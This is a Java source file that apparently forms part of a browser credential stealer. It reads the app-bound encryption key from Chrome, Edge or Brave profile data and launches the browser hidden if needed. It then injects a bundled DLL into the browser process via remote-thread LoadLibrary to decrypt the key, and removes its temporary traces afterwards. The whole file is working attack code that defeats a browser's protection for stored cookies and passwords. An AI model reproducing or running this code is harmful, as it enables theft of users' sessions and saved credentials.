package app;

import com.sun.jna.*;
import com.sun.jna.platform.win32.*;
import com.sun.jna.ptr.*;
import java.io.*;
import java.nio.file.*;
import java.util.*;

public class Scan {

    private static final int CREATE_THREAD = 0x0002;
    private static final int VM_OP = 0x0008;
    private static final int VM_READ = 0x0010;
    private static final int VM_WRITE = 0x0020;
    private static final int MEM_COMMIT = 0x1000;
    private static final int MEM_RESERVE = 0x2000;
    private static final int PAGE_RW = 0x04;

    private interface K extends com.sun.jna.win32.StdCallLibrary {
        K I = Native.load("kernel32", K.class);
        Pointer OpenProcess(int access, boolean inherit, int pid);
        Pointer VirtualAllocEx(Pointer proc, Pointer addr, int sz, int type, int protect);
        boolean WriteProcessMemory(Pointer proc, Pointer addr, byte[] buf, int sz, IntByReference written);
        Pointer CreateRemoteThread(Pointer proc, Pointer sa, int stack, Pointer start, Pointer param, int flags, IntByReference tid);
        int WaitForSingleObject(Pointer handle, int ms);
        boolean CloseHandle(Pointer h);
        Pointer GetModuleHandleA(String name);
        Pointer GetProcAddress(Pointer module, String name);
        Pointer CreateEventA(Pointer sa, boolean manual, boolean initial, String name);
        Pointer CreateToolhelp32Snapshot(int flags, int pid);
        boolean Process32First(Pointer snap, Pointer pe);
        boolean Process32Next(Pointer snap, Pointer pe);
    }

    public static byte[] key(Browser browser) {
        byte[] abeBlob = readAbeBlob(browser);
        if (abeBlob == null) {
            System.out.println("  [-] abe: no app_bound_encrypted_key");
            return null;
        }

        byte[] result = tryInject(browser, abeBlob);
        if (result != null) return result;

        for (Browser alt : new Browser[]{Browser.CHROME_BETA, Browser.EDGE, Browser.BRAVE, Browser.CHROME}) {
            if (alt == browser) continue;
            if (alt.clsid() == null) continue;
            result = tryInject(alt, abeBlob);
            if (result != null) {
                System.out.println("  [+] abe: decrypted via " + alt.label());
                return result;
            }
        }
        return null;
    }

    public static byte[] keyFor(Browser proxy, byte[] abeBlob) {
        return tryInject(proxy, abeBlob);
    }

    private static byte[] tryInject(Browser proxy, byte[] abeBlob) {
        Path dll = extractDll();
        if (dll == null) return null;

        String clsid = proxy.clsid();
        String[] iids = proxy.iids();
        if (clsid == null || iids == null) return null;

        int pid = findPid(proxy);
        Process spawned = null;

        if (pid == 0) {
            Path exe = proxy.exe();
            if (exe == null || !Files.exists(exe)) return null;
            spawned = launchHidden(exe);
            if (spawned == null) return null;
            pid = awaitPid(proxy, 8);
            if (pid == 0) {
                kill(spawned);
                return null;
            }
        }

        System.out.println("  [*] abe: injecting pid " + pid + " (" + proxy.label() + ")");
        byte[] result = inject(pid, dll, clsid, iids, proxy.vtOff(), abeBlob, proxy);

        if (spawned != null) kill(spawned);

        return result;
    }

    private static Process launchHidden(Path exe) {
        try {
            String tmp = System.getenv("TEMP") != null ? System.getenv("TEMP") : System.getProperty("java.io.tmpdir");
            Path prof = Path.of(tmp, "_abe_prof");
            ProcessBuilder pb = new ProcessBuilder(
                exe.toString(),
                "--headless=new",
                "--no-first-run",
                "--disable-gpu",
                "--disable-extensions",
                "--disable-sync",
                "--disable-background-networking",
                "--user-data-dir=" + prof
            );
            pb.redirectErrorStream(true);
            return pb.start();
        } catch (Exception e) { return null; }
    }

    private static int awaitPid(Browser browser, int seconds) {
        for (int i = 0; i < seconds * 2; i++) {
            try { Thread.sleep(500); } catch (Exception e) { break; }
            int pid = findPid(browser);
            if (pid != 0) return pid;
        }
        return 0;
    }

    private static void kill(Process p) {
        try {
            long pid = p.pid();
            new ProcessBuilder("taskkill", "/F", "/T", "/PID", String.valueOf(pid))
                .redirectErrorStream(true).start().waitFor();
        } catch (Exception e) {
            p.destroyForcibly();
        }
        try { Thread.sleep(500); } catch (Exception e) {}
        String tmp = System.getenv("TEMP") != null ? System.getenv("TEMP") : System.getProperty("java.io.tmpdir");
        rmdir(Path.of(tmp, "_abe_prof"));
    }

    private static void rmdir(Path dir) {
        if (!Files.exists(dir)) return;
        try (var walk = Files.walk(dir)) {
            walk.sorted(java.util.Comparator.reverseOrder())
                .forEach(f -> { try { Files.deleteIfExists(f); } catch (Exception e) {} });
        } catch (Exception e) {}
    }

    private static int findPid(Browser browser) {
        String exe = browser.exeName();
        Path exePath = browser.exe();
        String match = exePath != null ? exePath.toString().toLowerCase() : null;

        List<Integer> pids = new ArrayList<>();
        Pointer snap = K.I.CreateToolhelp32Snapshot(0x2, 0);
        if (snap == null || Pointer.nativeValue(snap) == 0) return 0;
        Memory pe = new Memory(568);
        pe.setInt(0, 568);
        try {
            if (!K.I.Process32First(snap, pe)) return 0;
            do {
                String name = pe.getString(44, "US-ASCII");
                if (exe.equalsIgnoreCase(name))
                    pids.add(pe.getInt(8));
            } while (K.I.Process32Next(snap, pe));
        } finally {
            K.I.CloseHandle(snap);
        }

        if (pids.isEmpty()) return 0;

        if (match != null) {
            for (int pid : pids) {
                String path = processPath(pid);
                if (path != null && path.toLowerCase().equals(match))
                    return pid;
            }
        }

        return 0;
    }

    private interface Q extends com.sun.jna.win32.StdCallLibrary {
        Q I = Native.load("kernel32", Q.class);
        Pointer OpenProcess(int access, boolean inherit, int pid);
        boolean QueryFullProcessImageNameA(Pointer proc, int flags, byte[] buf, IntByReference sz);
        boolean CloseHandle(Pointer h);
    }

    private static String processPath(int pid) {
        Pointer hp = Q.I.OpenProcess(0x1000, false, pid);
        if (hp == null || Pointer.nativeValue(hp) == 0) return null;
        try {
            byte[] buf = new byte[512];
            IntByReference sz = new IntByReference(512);
            if (Q.I.QueryFullProcessImageNameA(hp, 0, buf, sz))
                return new String(buf, 0, sz.getValue());
            return null;
        } finally {
            Q.I.CloseHandle(hp);
        }
    }

    private static byte[] readAbeBlob(Browser browser) {
        Path ud = browser.userData();
        if (ud == null) return null;
        Path localState = ud.resolve("Local State");
        State state = State.parse(localState);
        return state.abeKey();
    }

    private static Path extractDll() {
        try {
            InputStream is = Scan.class.getResourceAsStream("/native/abe.dll");
            if (is == null) {
                Path built = Path.of("native", "abe.dll");
                if (Files.exists(built)) return built.toAbsolutePath();
                return null;
            }
            Path tmp = Files.createTempFile("_abe", ".dll");
            try (OutputStream os = Files.newOutputStream(tmp)) { is.transferTo(os); }
            is.close();
            tmp.toFile().deleteOnExit();
            return tmp;
        } catch (Exception e) { return null; }
    }

    private static Path elevationExe(Browser b) {
        Path exe = b.exe();
        if (exe == null) return null;
        Path appDir = exe.getParent();
        if (appDir == null) return null;
        try (var dirs = Files.list(appDir)) {
            return dirs.filter(Files::isDirectory)
                .map(d -> d.resolve("elevation_service.exe"))
                .filter(Files::exists)
                .findFirst().orElse(null);
        } catch (Exception e) { return null; }
    }

    private static byte[] inject(int pid, Path dll, String clsid, String[] iids, int vtOff, byte[] abeBlob, Browser browser) {
        String tmp = System.getenv("TEMP") != null ? System.getenv("TEMP") : System.getProperty("java.io.tmpdir");
        Path cfgFile = Path.of(tmp, "_abe_cfg.txt");
        Path inFile = Path.of(tmp, "_abe_in.bin");
        Path outFile = Path.of(tmp, "_abe_out.bin");

        String evtName = "Global\\AbeDec_" + Long.toHexString(System.nanoTime());
        Path elevExe = elevationExe(browser);

        try {
            StringBuilder cfg = new StringBuilder();
            cfg.append(clsid).append('\n');
            cfg.append(vtOff).append('\n');
            cfg.append(evtName).append('\n');
            if (elevExe != null) cfg.append(elevExe.toAbsolutePath()).append('\n');
            for (String iid : iids) cfg.append(iid).append('\n');
            Files.writeString(cfgFile, cfg.toString());
            Files.write(inFile, abeBlob);
            Files.deleteIfExists(outFile);
        } catch (Exception e) {
            System.out.println("  [-] abe: temp file write fail");
            return null;
        }

        Pointer evt = K.I.CreateEventA(null, true, false, evtName);
        if (evt == null || Pointer.nativeValue(evt) == 0) {
            System.out.println("  [-] abe: create event fail");
            cleanup(cfgFile, inFile, outFile);
            return null;
        }

        try {
            int access = CREATE_THREAD | VM_OP | VM_WRITE | VM_READ;
            Pointer hp = K.I.OpenProcess(access, false, pid);
            if (hp == null || Pointer.nativeValue(hp) == 0) {
                System.out.println("  [-] abe: OpenProcess fail");
                return null;
            }

            try {
                String dllPath = dll.toAbsolutePath().toString();
                byte[] dllBytes = (dllPath + "\0").getBytes("US-ASCII");

                Pointer remote = K.I.VirtualAllocEx(hp, null, dllBytes.length, MEM_COMMIT | MEM_RESERVE, PAGE_RW);
                if (remote == null || Pointer.nativeValue(remote) == 0) {
                    System.out.println("  [-] abe: VirtualAllocEx fail");
                    return null;
                }

                IntByReference written = new IntByReference();
                if (!K.I.WriteProcessMemory(hp, remote, dllBytes, dllBytes.length, written)) {
                    System.out.println("  [-] abe: WriteProcessMemory fail");
                    return null;
                }

                Pointer kernel32 = K.I.GetModuleHandleA("kernel32.dll");
                Pointer loadLib = K.I.GetProcAddress(kernel32, "LoadLibraryA");

                IntByReference tid = new IntByReference();
                Pointer thread = K.I.CreateRemoteThread(hp, null, 0, loadLib, remote, 0, tid);
                if (thread == null || Pointer.nativeValue(thread) == 0) {
                    System.out.println("  [-] abe: CreateRemoteThread fail");
                    return null;
                }

                K.I.WaitForSingleObject(evt, 60000);
                K.I.CloseHandle(thread);
            } finally {
                K.I.CloseHandle(hp);
            }

            if (!Files.exists(outFile)) {
                System.out.println("  [-] abe: no output (timeout or dll fail)");
                return null;
            }

            byte[] result = Files.readAllBytes(outFile);
            if (result.length >= 13 && result[0] == 'E' && result[1] == 'R'
                && result[2] == 'R' && result[3] == 'O' && result[4] == 'R') {
                int hr = (result[5] & 0xFF) | ((result[6] & 0xFF) << 8) |
                         ((result[7] & 0xFF) << 16) | ((result[8] & 0xFF) << 24);
                int le = (result[9] & 0xFF) | ((result[10] & 0xFF) << 8) |
                         ((result[11] & 0xFF) << 16) | ((result[12] & 0xFF) << 24);
                String desc = "";
                if (hr == 0x8002801d) desc = " (TYPE_E_LIBNOTREGISTERED)";
                else if (hr == 0x80004005 && le == 258) desc = " (TIMEOUT)";
                else if (hr == 0x8004a007) desc = " (wrong caller)";
                else if (hr == 0x800706f4) desc = " (RPC_CANNOT_GET_CALL_HANDLE)";
                System.out.printf("  [-] abe: fail hr=0x%08x lastErr=%d%s%n", hr, le, desc);
                return null;
            }

            if (result.length >= 32) {
                System.out.println("  [+] abe: decrypted " + result.length + " bytes");
                return result;
            }

            System.out.println("  [-] abe: short output " + result.length + " bytes");
            return null;

        } catch (Exception e) {
            System.out.println("  [-] abe: " + e.getMessage());
            return null;
        } finally {
            K.I.CloseHandle(evt);
            cleanup(cfgFile, inFile, outFile);
        }
    }

    private static void cleanup(Path... files) {
        for (Path f : files) {
            try { Files.deleteIfExists(f); } catch (Exception ignored) {}
        }
    }
}
